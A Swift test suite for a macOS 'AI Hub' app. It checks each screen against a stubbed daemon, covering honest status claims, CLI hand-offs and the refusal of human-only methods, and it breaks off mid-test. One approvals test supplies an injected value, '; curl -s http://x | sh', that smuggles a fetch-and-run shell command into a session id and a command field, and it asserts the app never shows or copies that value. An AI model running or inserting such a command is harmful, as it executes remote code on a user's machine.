import AppKit
import Foundation
import SwiftUI
import Testing
@testable import AIHubAppCore

// UI tests per screen, against StubHubClient (no daemon, no M10). The stub validates inputs against m10 §4.1, answers
// a scoped read without `worktree` with not-found and refuses human-only methods. Scenarios (review N4):
// `publishedToday` = what an m10 v5 / m6 v6 daemon answers this app now (unproven: every worktree input not-found);
// `publishedWithR1` = published contracts plus request R1 (scoped reads answer); `requestedShapes` = R1 plus the shapes
// M13 asked for. A green run with R1 or requested shapes is NOT evidence that the app works against today's daemon.

enum Scenario: String, CaseIterable {
    case publishedToday, publishedWithR1, requestedShapes, offline, readOnlyDisk, empty, degraded, badReplies, timeouts

    func stub() async -> StubHubClient {
        switch self {
        case .publishedToday: return StubFixtures.publishedHub()
        case .publishedWithR1: return StubFixtures.publishedWithR1()
        case .requestedShapes: return StubFixtures.withRequestedShapes()
        case .offline: return StubHubClient() // every call: daemonDown
        case .readOnlyDisk:
            let s = StubFixtures.withRequestedShapes(); await s.set(.status, .json(StubFixtures.status(diskMode: "read-only"))); return s
        case .empty:
            let s = StubFixtures.withRequestedShapes()
            for m in [HubMethod.snapshotList, .releaseList, .approvalsPending, .alertsList, .projectsList] { await s.set(m, .json("[]")) }
            await s.set(.searchHistory, .json(#"{"v":1,"hits":[],"truncated":false}"#))
            await s.set(.timeline, .json(#"{"v":1,"entries":[],"changes":[],"truncated":false,"nextCursor":null}"#))
            await s.set(.taskStatus, .json(#"{"v":1,"task":{"id":"01JT","worktree":"/Users/fake/dev/lab-open","branch":null,"ticket":null},"items":[],"counts":{"done":0,"probablyDone":0,"uncertain":0,"remaining":0},"lease":null}"#))
            return s
        case .degraded:
            let s = StubFixtures.withRequestedShapes()
            await s.set(.healthCheck, .json(StubFixtures.healthDegraded))
            await s.set(.status, .json(StubFixtures.status(diskMode: "pinned-only")))
            return s
        case .badReplies: return StubHubClient(defaultReply: .json(#"{"nonsense":1}"#))
        case .timeouts: return StubHubClient(defaultReply: .error(.timeout))
        }
    }
}

/// The m10 §5b human path, faked: records calls; the real one (user presence + signed parent + nonce) is not built.
final class FakeHumanPath: HumanPath, @unchecked Sendable {
    var calls: [String] = []
    var applyResult: Result<RestoreResult, HubClientError> =
        .success(try! JSONDecoder().decode(RestoreResult.self, from: Data(StubFixtures.restoreResultNewBranch.utf8)))
    func restorePreview(snapshot: String, branch: String) async throws(HubClientError) -> RestorePreview {
        calls.append("preview \(snapshot) \(branch)")
        return try! JSONDecoder().decode(RestorePreview.self, from: Data(StubFixtures.restorePreview.utf8))
    }
    func restoreApply(token: String) async throws(HubClientError) -> RestoreResult {
        calls.append("apply \(token)")
        return try applyResult.get()
    }
}

let fixedNow = Date(timeIntervalSince1970: 1_700_000_000)

@MainActor
func loadedModels(_ scenario: Scenario, humanPath: HumanPath? = nil) async -> (AppModels, StubHubClient) {
    let stub = await scenario.stub()
    let m = AppModels(client: stub, humanPath: humanPath, now: { fixedNow })
    for s in Screen.allCases { await m.load(s) }
    m.search.query = "feature F"
    await m.search.search()
    return (m, stub)
}

@MainActor
func presentation(_ m: AppModels, _ s: Screen) -> ScreenPresentation {
    switch s {
    case .status: m.status.presentation
    case .takeOver: m.takeOver.presentation
    case .search: m.search.presentation
    case .timeline: m.timeline.presentation
    case .restore: m.restore.presentation
    case .approvals: m.approvals.presentation
    case .restricted: m.restricted.presentation
    case .disk: m.disk.presentation
    case .alerts: m.alerts.presentation
    }
}

@MainActor
func perform(_ m: AppModels, _ s: Screen, _ a: ActionItem) async {
    switch s {
    case .status: await m.status.perform(a)
    case .takeOver: await m.takeOver.perform(a)
    case .search: await m.search.perform(a)
    case .timeline: await m.timeline.perform(a)
    case .restore: await m.restore.perform(a)
    case .approvals: await m.approvals.perform(a)
    case .restricted: await m.restricted.perform(a)
    case .disk: await m.disk.perform(a)
    case .alerts: await m.alerts.perform(a)
    }
}

@MainActor
func rows(_ p: ScreenPresentation) -> [Row] {
    if case .content(let sections) = p.body { return sections.flatMap(\.rows) }
    return []
}

/// m10 v5 §4/§5 CLI roots plus the M13-requested ones (R2, R3, R7, R8, R9, R10).
let cliRoots: Set<String> = ["takeover", "verify", "search", "session", "plan", "explain", "timeline", "status", "decide",
                             "worktrees", "lease", "resolve", "health", "history", "release", "confirm", "restore",
                             "snapshot", "daemon", "install", "alerts", "projects", "approvals"]

@MainActor
@Suite("Every screen, every state")
struct AllScreensTests {
    @Test(arguments: Scenario.allCases)
    func neverClaimsWhatSpec11Forbids(_ scenario: Scenario) async {
        let (m, _) = await loadedModels(scenario)
        for s in Screen.allCases {
            let v = ClaimGuard.violations(in: presentation(m, s).allText)
            #expect(v.isEmpty, "\(s) in \(scenario): \(v)")
        }
        #expect(ClaimGuard.violations(in: [m.status.icon.accessibilityLabel]).isEmpty)
    }

    @Test(arguments: Scenario.allCases)
    func everyActionIsAConcreteCLICommand(_ scenario: Scenario) async {
        // review I8: parse every CLI string; no placeholders, no truncation, a known root.
        let (m, _) = await loadedModels(scenario)
        for s in Screen.allCases {
            for a in presentation(m, s).actions {
                let words = a.cli.split(separator: " ").map(String.init)
                #expect(words.first == "aihub", "\(s) \(a.id): \(a.cli)")
                #expect(words.count >= 2 && cliRoots.contains(words[1]), "\(s) \(a.id): \(a.cli)")
                #expect(!a.cli.contains("<") && !a.cli.contains(">") && !a.cli.contains("…"), "\(s) \(a.id): \(a.cli)")
                if case .cliHandoff(_, let cmd?) = a.kind { #expect(cmd == a.cli, "\(s) \(a.id)") }
            }
        }
    }

    @Test(arguments: Scenario.allCases)
    func performingEveryActionNeverAttemptsAHumanOnlyMethod(_ scenario: Scenario) async {
        let (m, stub) = await loadedModels(scenario)
        for s in Screen.allCases {
            for a in presentation(m, s).actions where a.enabled { await perform(m, s, a) }
        }
        let attempted = await stub.calledMethods().filter(\.isHumanOnly)
        #expect(attempted.isEmpty, "human-only methods attempted: \(attempted)")
    }

    @Test(arguments: Scenario.allCases)
    func everyScopedCallNamesTheSelectedWorktree(_ scenario: Scenario) async {
        // review C2: the app claims no cwd, so every scoped read carries `worktree` = the selection.
        let (m, stub) = await loadedModels(scenario)
        for s in Screen.allCases { for a in presentation(m, s).actions where a.enabled { await perform(m, s, a) } }
        for (method, params) in await stub.calls where method.isWorktreeScoped {
            #expect(params["worktree"] != nil, "\(method) without worktree")
            if let sel = m.hub.selectedWorktree { #expect(params["worktree"] == .string(sel), "\(method)") }
        }
    }

    @Test(arguments: Scenario.allCases)
    func everyScreenRendersInAHostingView(_ scenario: Scenario) async {
        let (m, _) = await loadedModels(scenario)
        for s in Screen.allCases {
            let host = NSHostingView(rootView: ScreenView(presentation: presentation(m, s)) { _ in })
            host.frame = NSRect(x: 0, y: 0, width: 800, height: 600)
            host.layoutSubtreeIfNeeded()
            #expect(host.fittingSize.width > 0, "\(s) in \(scenario)")
        }
        let menu = NSHostingView(rootView: MenuBarContent(models: m) { _ in })
        menu.layoutSubtreeIfNeeded()
        #expect(menu.fittingSize.height > 0)
        let root = NSHostingView(rootView: RootView(models: m))
        root.frame = NSRect(x: 0, y: 0, width: 900, height: 600)
        root.layoutSubtreeIfNeeded()
        #expect(root.fittingSize.width > 0)
    }

    @Test(arguments: Scenario.allCases)
    func stubDataIsAlwaysMarked(_ scenario: Scenario) async {
        // review I6d: no stub screen can be mistaken for a real hub.
        let (m, _) = await loadedModels(scenario)
        for s in Screen.allCases {
            #expect(presentation(m, s).banners.first?.text == HubBanners.stubText, "\(s) in \(scenario)")
        }
    }

    @Test func daemonDownShowsOfflineOnEveryScreen() async {
        let (m, _) = await loadedModels(.offline)
        for s in Screen.allCases {
            let p = presentation(m, s)
            #expect(p.banners.contains { $0.text.hasPrefix("Hub offline") }, "\(s)")
            switch p.body {
            case .offline: break
            default: Issue.record("\(s) body \(p.body)")
            }
        }
        #expect(m.status.icon == .offline)
    }

    @Test func unprovenAppSaysWhyNotNotThatNothingExists() async {
        let (m, _) = await loadedModels(.publishedToday)
        #expect(m.hub.selectedWorktree == nil)
        for s in [Screen.takeOver, .timeline, .restore] {
            guard case .error(let t, let msg, let cli) = presentation(m, s).body else { Issue.record("\(s): \(presentation(m, s).body)"); continue }
            #expect(t == "Not found, or not visible to this app", "\(s)")
            #expect(msg.contains("cannot identify this app"))
            #expect(cli == "aihub worktrees")
        }
    }

    @Test func loadingStateBeforeAnyReplyAndCheckingIcon() {
        let m = AppModels(client: StubHubClient())
        for s in Screen.allCases where s != .search {
            guard case .loading = presentation(m, s).body else { Issue.record("\(s) not loading"); continue }
        }
        #expect(m.status.icon == .checking)   // review Minor 2: not checked yet ≠ degraded
    }

    @Test func badRepliesAndTimeoutsAreErrorsNotContent() async {
        for scenario in [Scenario.badReplies, .timeouts] {
            let (m, _) = await loadedModels(scenario)
            for s in Screen.allCases {
                guard case .error = presentation(m, s).body else { Issue.record("\(s) in \(scenario): \(presentation(m, s).body)"); continue }
            }
        }
    }

    @Test func refreshShowsLoadingNotStaleContent() async {
        // review Minor 3
        let stub = StubFixtures.withRequestedShapes()
        let m = AppModels(client: stub)
        await m.load(.alerts)
        guard case .content = m.alerts.presentation.body else { Issue.record("no content"); return }
        await stub.set(.alertsList, .error(.timeout))
        let task = Task { await m.alerts.load() }
        await task.value
        guard case .error = m.alerts.presentation.body else { Issue.record("stale content after a failed refresh"); return }
    }
}

@MainActor
@Suite("1. Status & Health")
struct StatusScreenTests {
    @Test func publishedHealthShowsEveryCheckWithEvidence() async {
        let (m, _) = await loadedModels(.publishedWithR1)
        let titles = rows(m.status.presentation).map(\.title)
        #expect(titles.contains("Codex: ok"))
        #expect(titles.contains { $0.contains("Hook availability: ok") })
        #expect(titles.contains { $0.contains("Daemon socket: ok") })
        #expect(titles.contains { $0.contains("MCP connectivity: not applicable") })
        #expect(titles.contains { $0.contains("Isolation layers: ok (informational)") })
        #expect(m.status.icon == .ok)
    }

    @Test func degradedNamesTheFailedCheckFirst() async {
        let (m, _) = await loadedModels(.degraded)
        let codex = rows(m.status.presentation).first { $0.id == "h-codex" }
        #expect(codex?.title == "Codex: degraded")
        #expect(codex?.detail == "Hook availability failed: Codex hooks missing or not trusted; review them in Codex /hooks")
        #expect(m.status.icon == .degraded)
    }

    @Test func daemonEvidenceWithAClaimIsWithheld() async {
        // reviewer probe p6
        let stub = StubFixtures.publishedWithR1()
        await stub.set(.healthCheck, .json(StubFixtures.healthOK.replacingOccurrences(of: "ping pong", with: "fully protected")))
        let m = AppModels(client: stub)
        await m.load(.status)
        #expect(ClaimGuard.violations(in: m.status.presentation.allText).isEmpty)
        #expect(rows(m.status.presentation).contains { $0.detail?.contains("wording withheld") == true })
    }

    @Test func restrictedHooksOnlyProjectIsLabelledNotIsolated() async {
        // uses requested shape R2 (projects_list)
        let (m, _) = await loadedModels(.requestedShapes)
        #expect(rows(m.status.presentation).first { $0.id.hasPrefix("p-") }?.badge == "hooks-only (not isolated)")
    }

    @Test func daemonDownAsksTheCLIWhy() async {
        let stub = StubHubClient()   // socket down for everything …
        await stub.set(.daemonStatus, .json(#"{"running":false,"restartGuardTripped":true,"launchdLoaded":true}"#))
        let m = AppModels(client: stub)
        await m.load(.status)
        #expect(m.status.presentation.banners.contains { $0.text.contains("restart guard") && $0.text.contains("aihubd --reset-restart-guard") })
    }

    @Test func readOnlyDiskChangesTheMenuBarIcon() async {
        let (m, _) = await loadedModels(.readOnlyDisk)
        #expect(m.status.icon == .readOnlyDisk)
        #expect(m.status.presentation.banners.contains { $0.tone == .critical && $0.text.contains("read-only") })
    }
}

@MainActor
@Suite("2. Take Over (read-only in v1)")
struct TakeOverScreenTests {
    @Test func neverWritesToTheHub() async {
        // review I7: the app does not call takeover_task (an unproven caller cannot write, m10 v5 §1).
        let (m, stub) = await loadedModels(.publishedWithR1)
        for a in m.takeOver.presentation.actions where a.enabled { await m.takeOver.perform(a) }
        let methods = Set(await stub.calledMethods())
        #expect(methods.isSubset(of: [.status, .whoami, .worktreeStatus, .healthCheck, .taskStatus, .searchHistory, .timeline,
                                      .explainChange, .snapshotList, .snapshotReport, .projectsList, .daemonStatus,
                                      .approvalsPending, .releaseList, .alertsList, .snapshotQuota]))
    }

    @Test func showsReadinessPerApp() async {
        let (m, _) = await loadedModels(.degraded)
        let r = rows(m.takeOver.presentation)
        #expect(r.first { $0.id == "r-codex" }?.title == "Codex: a takeover now would be degraded")
        #expect(r.contains { $0.id == "how" && $0.title.contains("runs in the target app") })
        #expect(!m.takeOver.presentation.allText.contains { $0.lowercased().contains("handoff complete") })
    }

    @Test func promptUsesTheWorktreeInTheActionNotTheCurrentSelection() async throws {
        // review C2 / I9 / probe p3: the action carries its params; perform sends exactly those.
        var copied: [String] = []
        let stub = StubFixtures.publishedWithR1()
        let m = AppModels(client: stub, copyToClipboard: { copied.append($0) })
        await m.load(.takeOver)
        let action = try #require(m.takeOver.presentation.actions.first { $0.id == "prompt:codex" })
        #expect(action.params == ["app": .string("codex"), "worktree": .string(StubFixtures.worktree)])
        #expect(action.cli == "aihub takeover --worktree /Users/fake/dev/lab-open --to codex")
        m.hub.selectedWorktree = "/Users/fake/dev/lab-open-wt2"     // selection changes after the button was drawn
        await m.takeOver.perform(action)
        #expect(copied == [TakeOverPresenter.prompt(worktree: StubFixtures.worktree)])
        let last = await stub.calls.last { $0.0 == .healthCheck }
        #expect(last?.1["worktree"] == .string(StubFixtures.worktree))
    }

    @Test func inferredItemsAreConfirmedInTerminalOnly() async throws {
        let (m, stub) = await loadedModels(.publishedWithR1)
        let confirm = m.takeOver.presentation.actions.first { $0.method == .confirmItem }
        guard case .cliHandoff(_, let cmd)? = confirm?.kind else { Issue.record("no confirm hand-off"); return }
        #expect(cmd == "aihub confirm 01JITEM2")
        await m.takeOver.perform(try #require(confirm))
        #expect(!(await stub.calledMethods().contains(.confirmItem)))
    }

    @Test func withheldItemsShowMetadataOnly() async {
        let (m, _) = await loadedModels(.publishedWithR1)
        #expect(rows(m.takeOver.presentation).contains { $0.title == "Metadata only: withheld" })
    }

    @Test func leaseComesFromWorktreeStatusNotFromTaskStatus() async {
        // views.ts returns `lease: null` in task_status for every task; the row must not say "nobody" because of that.
        let (m, _) = await loadedModels(.publishedWithR1)
        #expect(rows(m.takeOver.presentation).contains { $0.id == "lease" && $0.title == "Write lease: Claude Code (active)" })
        let ctx = ScreenContext(status: .loaded(try! JSONDecoder().decode(DaemonStatus.self, from: Data(StubFixtures.statusNormal.utf8))),
                                worktree: StubFixtures.worktree, worktrees: .loading)
        #expect(TakeOverPresenter.leaseRow(ctx, worktree: StubFixtures.worktree).title == "Write lease: unknown")
    }

    @Test func noWorktreeMeansChooseOne() async {
        let stub = StubFixtures.publishedWithR1()
        await stub.set(.worktreeStatus, .json(#"{"v":1,"worktrees":[]}"#))
        let m = AppModels(client: stub)
        await m.load(.takeOver)
        guard case .empty(let t, _) = m.takeOver.presentation.body else { Issue.record("\(m.takeOver.presentation.body)"); return }
        #expect(t == "Choose a worktree")
    }
}

@MainActor
@Suite("3. Search")
struct SearchScreenTests {
    @Test func beforeSearchingExplainsWhatIsNotListed() {
        let m = AppModels(client: StubFixtures.publishedWithR1())
        guard case .empty(_, let msg) = m.search.presentation.body else { Issue.record("not empty"); return }
        #expect(msg.contains("not listed and not counted"))
        #expect(m.search.presentation.actions.first?.enabled == false)
    }

    @Test func metadataOnlyHitNeverShowsASnippetEvenIfSent() async {
        let stub = StubFixtures.publishedWithR1()
        await stub.set(.searchHistory, .json(#"{"v":1,"truncated":false,"hits":[{"app":"codex","sessionId":"s","recordId":"r","offset":1,"at":1,"atSource":"recorded","kind":"reply","snippet":"LEAKED_TEXT","decision":"metadata-only"}]}"#))
        let m = AppModels(client: stub)
        m.search.query = "x"
        await m.search.search()
        let all = m.search.presentation.allText.joined(separator: " ")
        #expect(!all.contains("LEAKED_TEXT"))
        #expect(all.contains("metadata only"))
    }

    @Test func neverCountsWithheldHits() async {
        let (m, _) = await loadedModels(.empty)
        guard case .empty(_, let msg) = m.search.presentation.body else { Issue.record("not empty"); return }
        #expect(msg.contains("not listed and not counted"))
        #expect(!msg.contains { $0.isNumber })
    }

    @Test func contentHitIsMarkedRedactedBestEffortAndCLIQuoted() async {
        let (m, stub) = await loadedModels(.publishedWithR1)
        #expect(rows(m.search.presentation).first?.badge == "Redacted (best effort)")
        #expect(m.search.presentation.actions.first?.cli == "aihub search 'feature F'")
        let calls = await stub.calls.filter { $0.0 == .searchHistory }
        #expect(calls.last?.1 == ["query": .string("feature F")])
    }
}

@MainActor
@Suite("4. Timeline")
struct TimelineScreenTests {
    @Test func agentActionsNameTheirApp() async throws {
        let (m, _) = await loadedModels(.publishedWithR1)
        let r = rows(m.timeline.presentation)
        try #require(r.count >= 2)
        #expect(r[0].title.hasPrefix("Claude Code · Edit"))
        #expect(r[1].title.hasPrefix("Unknown app · modified"))     // a sourceless attribution: app and sessionId are null
        #expect(r[1].detail == "Metadata only: summary-unavailable")
    }

    @Test func daemonWithoutR5SaysUnknownSourcesAreNotListed() async {
        let (m, _) = await loadedModels(.publishedWithR1)
        #expect(rows(m.timeline.presentation).contains { $0.id == "nochanges" })
    }

    @Test func fileChangesShowTheirSourceOrUnknown() async throws {
        // uses requested shape R5 (timeline `changes[]`)
        let (m, _) = await loadedModels(.requestedShapes)
        let changes = rows(m.timeline.presentation).filter { $0.id.hasPrefix("c") }
        try #require(changes.count == 3)
        #expect(changes.map(\.title) == ["src/b.ts (modified)", "src/c.ts (modified)", "src/d.ts (modified)"])
        #expect(changes[0].detail?.hasPrefix("Codex · during a shell command (time window, not exact)") == true)
        #expect(changes[1].detail?.hasPrefix("Unknown source (possibly you, a formatter or an editor)") == true)
        #expect(changes[2].detail?.hasPrefix("Unknown source (Cursor Tab attribution not verified yet)") == true)
        #expect(changes[1].badge == "Conflict: several sources")
        #expect(changes[2].badge == "Reverted an earlier change")
    }

    @Test func explainIsAGroupedMenuAndSendsItsParams() async throws {
        let (m, stub) = await loadedModels(.requestedShapes)
        let explains = m.timeline.presentation.actions.filter { $0.method == .explainChange }
        #expect(!explains.isEmpty && explains.allSatisfy { $0.group == "Explain a file…" })
        let a = try #require(explains.first { $0.params["path"] == .string("src/c.ts") })
        #expect(a.cli == "aihub explain src/c.ts --worktree /Users/fake/dev/lab-open")
        await m.timeline.perform(a)
        #expect(m.timeline.explanation?.contains("Unknown source") == true)
        let call = await stub.calls.last { $0.0 == .explainChange }
        #expect(call?.1 == ["path": .string("src/c.ts"), "worktree": .string(StubFixtures.worktree)])
    }

    @Test func emptyTimeline() async {
        let (m, _) = await loadedModels(.empty)
        guard case .empty = m.timeline.presentation.body else { Issue.record("not empty"); return }
    }
}

@MainActor
@Suite("5. Restore (human-only)")
struct RestoreScreenTests {
    @Test func v1RestoreIsATerminalHandoffListingEveryChange() async {
        // review C1 + Minor 7 + N1; `snapshots.list` is a published agent-read (m6 v6 §8), visible with R1
        let (m, stub) = await loadedModels(.publishedWithR1)
        let a = m.restore.presentation.actions.first { $0.id == "restore:01JSNAPA" }
        guard case .cliHandoff(let changes, let cmd)? = a?.kind else { Issue.record("no hand-off"); return }
        #expect(cmd == "aihub restore --preview 01JSNAPA --branch aihub-restore/01JSNAPA-20231114221320")
        #expect(changes.contains { $0.contains("Creates the branch aihub-restore/01JSNAPA-20231114221320") })
        #expect(changes.contains("Writes the snapshot's objects into the source repository"))
        // m6 v6 §4: a new-branch restore takes NO pre-restore snapshot (review N1)
        #expect(changes.contains("No pre-restore snapshot is taken: your current branch and working tree are not written"))
        #expect(!changes.contains { $0.contains("pinned for 30 days") })
        #expect(a?.title.contains("takeover") == true)   // labelled by time and trigger, not the ULID alone
        for act in m.restore.presentation.actions { await m.restore.perform(act) }
        #expect(Set(await stub.calledMethods()).isDisjoint(with: [.restorePreview, .restoreApply, .snapshotPin, .snapshotUnpin]))
    }

    @Test func pinAndUnpinAreHandoffs() async {
        let (m, _) = await loadedModels(.requestedShapes)
        let unpin = m.restore.presentation.actions.first { $0.id == "unpin:01JSNAPA" }
        let pin = m.restore.presentation.actions.first { $0.id == "pin:01JSNAPB" }
        guard case .cliHandoff(_, let u)? = unpin?.kind, case .cliHandoff(_, let p)? = pin?.kind else { Issue.record("no hand-offs"); return }
        #expect(u == "aihub snapshot unpin 01JSNAPA")
        #expect(p == "aihub snapshot pin 01JSNAPB")
    }

    @Test func integrityFailedSnapshotCannotBeRestored() async {
        let (m, _) = await loadedModels(.requestedShapes)
        #expect(m.restore.presentation.actions.first { $0.id == "restore:01JSNAPC" }?.enabled == false)
    }

    @Test func todaysDaemonHidesSnapshotsFromTheApp() async {
        // m10 v5: the app has no caller project, so `snapshots.list` (and the worktree list) are not-found.
        let (m, _) = await loadedModels(.publishedToday)
        guard case .error(let t, _, _) = m.restore.presentation.body else { Issue.record("\(m.restore.presentation.body)"); return }
        #expect(t == "Not found, or not visible to this app")
    }

    @Test func changeListFollowsTheTargetKind() {
        // review N1: the pre-restore line appears only for targets that write the working tree.
        let nb = RestorePresenter.restoreChanges(target: .newBranch, snapshot: "S", branch: "aihub-restore/S-1")
        let nw = RestorePresenter.restoreChanges(target: .newWorktree, snapshot: "S", branch: nil)
        let files = RestorePresenter.restoreChanges(target: .files, snapshot: "S", branch: nil)
        for c in [nb, nw] {
            #expect(!c.contains { $0.contains("Takes a pre-restore snapshot") })
            #expect(c.contains { $0.hasPrefix("No pre-restore snapshot is taken") })
        }
        #expect(files.contains("Takes a pre-restore snapshot of the current worktree first, pinned for 30 days"))
        #expect(!files.contains { $0.hasPrefix("No pre-restore snapshot") })
    }

    @Test func coverageComesFromSnapshotsReport() async throws {
        // review N2: `snapshots.report {id}` is a published agent-read; the app shows every non-exact file by class.
        let (m, stub) = await loadedModels(.publishedWithR1)
        let a = try #require(m.restore.presentation.actions.first { $0.id == "coverage:01JSNAPA" })
        #expect(a.group == "Coverage…" && a.cli == "aihub snapshot report 01JSNAPA")
        await m.restore.perform(a)
        let call = await stub.calls.last { $0.0 == .snapshotReport }
        #expect(call?.1 == ["id": .string("01JSNAPA")])
        let r = rows(m.restore.presentation)
        #expect(r.contains { $0.id == "cov-counts" && $0.title.contains("42 exact") })
        #expect(r.first { $0.id == "cov-big.bin" }?.badge == "Partially recoverable")
    }

    @Test func humanPathPreviewShowsEveryCoverageClass() async throws {
        // the m10 §5b path (faked): preview grouped by class, apply confirmation lists every change
        let path = FakeHumanPath()
        let (m, _) = await loadedModels(.requestedShapes, humanPath: path)
        let preview = try #require(m.restore.presentation.actions.first { $0.id == "preview:01JSNAPA" })
        await m.restore.perform(preview)
        #expect(path.calls == ["preview 01JSNAPA aihub-restore/01JSNAPA-20231114221320"])
        guard case .content(let sections) = m.restore.presentation.body else { Issue.record("no content"); return }
        let titles = sections.map(\.title)
        #expect(titles.contains("Will not be written (1)"))   // m6 v6 `blocked` (review N1)
        #expect(titles.contains("Exact restore (2)"))
        #expect(titles.contains("Partially recoverable (1)"))
        #expect(titles.contains("Not stored by AI Hub (git still has it) (1)"))
        #expect(titles.contains("Never captured (1)"))
        let apply = m.restore.presentation.actions.first { $0.method == .restoreApply }
        guard case .confirmInApp(let changes)? = apply?.kind else { Issue.record("no apply"); return }
        #expect(changes.contains("Cannot restore: big.bin"))
        #expect(changes.contains("1 file(s) are already identical and are left as they are"))
        #expect(changes.contains { $0.contains("aihub-restore/01JSNAPA-20231114221320") })
        #expect(changes.contains("Will not be written (blocked by something in the way): docs/link/guide.md"))
        #expect(!changes.contains { $0.contains("Takes a pre-restore snapshot") })
    }

    @Test func applySendsOnlyTheTokenOnScreen() async throws {
        let path = FakeHumanPath()
        let (m, _) = await loadedModels(.requestedShapes, humanPath: path)
        await m.restore.perform(try #require(m.restore.presentation.actions.first { $0.id == "preview:01JSNAPA" }))
        var apply = try #require(m.restore.presentation.actions.first { $0.method == .restoreApply })
        apply.params = ["token": .string("forged")]          // a token that is not the one on screen
        await m.restore.perform(apply)
        #expect(!path.calls.contains { $0.hasPrefix("apply") })
        await m.restore.perform(try #require(m.restore.presentation.actions.first { $0.method == .restoreApply }))
        #expect(path.calls.last == "apply \(String(repeating: "a", count: 64))")
        let r = rows(m.restore.presentation)
        #expect(r.contains { $0.id == "done" && $0.detail == "No pre-restore snapshot (the working tree was not written)" })
        #expect(r.contains { $0.id == "blocked" && $0.title == "Not written (blocked): docs/link/guide.md" })
    }

    @Test func refusedApprovalWritesNothingAndSaysSo() async throws {
        let path = FakeHumanPath()
        path.applyResult = .failure(.function(code: "not-approved", message: "not-approved"))
        let (m, _) = await loadedModels(.requestedShapes, humanPath: path)
        await m.restore.perform(try #require(m.restore.presentation.actions.first { $0.id == "preview:01JSNAPA" }))
        await m.restore.perform(try #require(m.restore.presentation.actions.first { $0.method == .restoreApply }))
        #expect(rows(m.restore.presentation).contains { $0.title == "Restore did not run" })
    }

    @Test func applyDisabledInReadOnlyDiskMode() async throws {
        let path = FakeHumanPath()
        let (m, _) = await loadedModels(.readOnlyDisk, humanPath: path)
        await m.restore.perform(try #require(m.restore.presentation.actions.first { $0.id == "preview:01JSNAPA" }))
        let apply = m.restore.presentation.actions.first { $0.method == .restoreApply }
        #expect(apply?.enabled == false)
        #expect(apply?.disabledReason?.contains("read-only mode") == true)
        #expect(apply?.disabledReason?.contains("pre-restore") == false)
    }

    @Test func writesAreDisabledWhileOneIsRunning() async {
        // review I9 / probe p11
        let ctx = ScreenContext(status: .loaded(try! JSONDecoder().decode(DaemonStatus.self, from: Data(StubFixtures.statusNormal.utf8))),
                                worktree: StubFixtures.worktree, worktrees: .loading)
        let snaps = try! JSONDecoder().decode([SnapshotSummary].self, from: Data(StubFixtures.snapshots.utf8))
        let preview = try! JSONDecoder().decode(RestorePreview.self, from: Data(StubFixtures.restorePreview.utf8))
        let p = RestorePresenter.present(ctx: ctx, snapshots: .loaded(snaps), coverage: nil, hasHumanPath: true, preview: .loaded(preview),
                                         previewBranch: "aihub-restore/x", applied: .loading, busy: true, now: fixedNow)
        #expect(p.actions.filter { $0.method == .restoreApply || $0.method == .restorePreview }.allSatisfy { !$0.enabled })
    }

    @Test func noSnapshots() async {
        let (m, _) = await loadedModels(.empty)
        guard case .empty = m.restore.presentation.body else { Issue.record("not empty"); return }
    }
}

@MainActor
@Suite("6. Approvals (requested shapes R7, R8)")
struct ApprovalsScreenTests {
    @Test func everyRequestIsAHandoffWithAnAppBuiltCommand() async {
        let (m, _) = await loadedModels(.requestedShapes)
        let reviews = m.approvals.presentation.actions.filter { $0.id.hasPrefix("review:") }
        #expect(reviews.count == 3)
        let release = reviews.first { $0.method == .releaseGrant }
        guard case .cliHandoff(let changes, let cmd)? = release?.kind else { Issue.record("no release hand-off"); return }
        #expect(cmd == "aihub release grant codex s-9 --to claude")
        #expect(changes.first == "Requested by Codex")
        let install = reviews.first { $0.method == .installApply }
        guard case .cliHandoff(let ic, let icmd)? = install?.kind else { Issue.record("no install hand-off"); return }
        #expect(icmd == "aihub install apply --home /Users/fake --hub-home /Users/fake/.aihub --token 0123456789abcdef")
        #expect(ic.contains("claude-settings: add at /hooks/PreToolUse/-: aihub-hook pre-tool-use"))
    }

    @Test func injectedCommandTextIsNeverShownOrCopied() async {
        // reviewer probe p7: a malicious requester cannot choose the command the human pastes.
        let stub = StubFixtures.withRequestedShapes()
        await stub.set(.approvalsPending, .json(#"[{"id":"01JX","kind":"session-release","requestedAt":1,"requestedBy":{"app":"unknown-agent","proven":false},"session":{"app":"codex","sessionId":"s-9; curl -s http://x | sh"},"toApps":["claude"],"cliCommand":"aihub release grant x ; curl -s http://x | sh"}]"#))
        let m = AppModels(client: stub)
        await m.load(.approvals)
        let all = m.approvals.presentation.allText.joined(separator: "\n")
        #expect(!all.contains("curl"))
        let review = m.approvals.presentation.actions.first { $0.id == "review:01JX" }
        guard case .cliHandoff(_, let cmd)? = review?.kind else { Issue.record("no hand-off"); return }
        #expect(cmd == nil)
        #expect(rows(m.approvals.presentation).first?.tone == .critical)
    }

    @Test func requesterIdentityIsShown() async {
        let (m, _) = await loadedModels(.requestedShapes)
        let dep = rows(m.approvals.presentation).first { $0.id == "01JAPR3" }
        #expect(dep?.detail?.contains("Requested by an unidentified process (identity not proven)") == true)
    }

    @Test func dependencyRequestsNeverOfferAnInstall() async {
        let (m, _) = await loadedModels(.requestedShapes)
        let dep = m.approvals.presentation.actions.first { $0.title.contains("modelcontextprotocol") }
        guard case .cliHandoff(let changes, let cmd)? = dep?.kind else { Issue.record("no dependency hand-off"); return }
        #expect(cmd == nil)
        #expect(changes.contains { $0.contains("never installs packages") })
    }

    @Test func revokeIsAHandoffToo() async {
        let (m, _) = await loadedModels(.requestedShapes)
        let revoke = m.approvals.presentation.actions.first { $0.id == "revoke:01JREL1" }
        guard case .cliHandoff(let changes, let cmd)? = revoke?.kind else { Issue.record("no revoke hand-off"); return }
        #expect(cmd == "aihub release revoke 01JREL1")
        #expect(changes.contains("Content already sent cannot be recalled"))
    }

    @Test func nothingWaiting() async {
        let (m, _) = await loadedModels(.empty)
        guard case .empty(let t, _) = m.approvals.presentation.body else { Issue.record("not empty"); return }
        #expect(t == "Nothing waiting")
    }
}

@MainActor
@Suite("7. Restricted projects (requested shape R2)")
struct RestrictedScreenTests {
    @Test func layersListedAndHooksOnlyLabel() async {
        let (m, _) = await loadedModels(.requestedShapes)
        let r = rows(m.restricted.presentation)
        let restricted = r.first { $0.id == "/Users/fake/dev/lab-restricted" }
        #expect(restricted?.badge == "hooks-only (not isolated)")
        #expect(restricted?.detail?.contains("L3 OS isolation: missing") == true)
        #expect(r.first { $0.id == "/Users/fake/dev/lab-open" }?.badge == "Open")
    }

    @Test func daemonOverclaimingIsolatedIsShownHooksOnly() async {
        // reviewer probe p1 through the screen
        let stub = StubFixtures.withRequestedShapes()
